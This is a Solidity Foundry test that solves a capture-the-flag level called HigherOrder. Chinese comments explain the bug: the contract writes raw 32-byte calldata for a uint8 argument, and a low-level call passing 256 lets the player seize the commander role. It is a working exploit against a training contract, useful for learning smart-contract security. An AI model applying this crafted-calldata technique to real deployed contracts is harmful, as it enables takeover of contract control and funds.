// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";

interface IHigherOrder {
    function registerTreasury(uint8) external;
    function claimLeadership() external;
    function commander() external view returns (address);
    function treasury() external view returns (uint256);
}

interface IHigherOrderFactory {
    function createInstance(address _player) external payable returns (address);
    function validateInstance(address payable _instance, address _player) external view returns (bool);
}

// Level 35: HigherOrder —— 类型声明 uint8 但汇编直接写 32 字节 calldata
// 0.6 的 ABI 解码不检查高位 → 传 256 → treasury = 256 > 255 → 夺 commander
contract Level35_HigherOrder_Test is Test {
    address public player = makeAddr("player");
    IHigherOrderFactory public factory;
    IHigherOrder public instance;

    function setUp() public {
        bytes memory code = vm.getCode("HigherOrderFactory.sol:HigherOrderFactory");
        address addr;
        assembly {
            addr := create(0, add(code, 0x20), mload(code))
        }
        factory = IHigherOrderFactory(addr);
        instance = IHigherOrder(factory.createInstance(player));
    }

    function test_Solve() public {
        // 用低级 call 传 256（0.8 编译器拒绝 uint8(256) 的类型检查）
        (bool ok,) = address(instance).call(abi.encodeWithSignature("registerTreasury(uint8)", uint256(256)));
        assertTrue(ok, "registerTreasury failed");
        assertEq(instance.treasury(), 256, "treasury should be 256 (full 32-byte write)");

        vm.prank(player);
        instance.claimLeadership();

        assertEq(instance.commander(), player, "commandership not taken");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 35 not cleared"
        );
    }
}
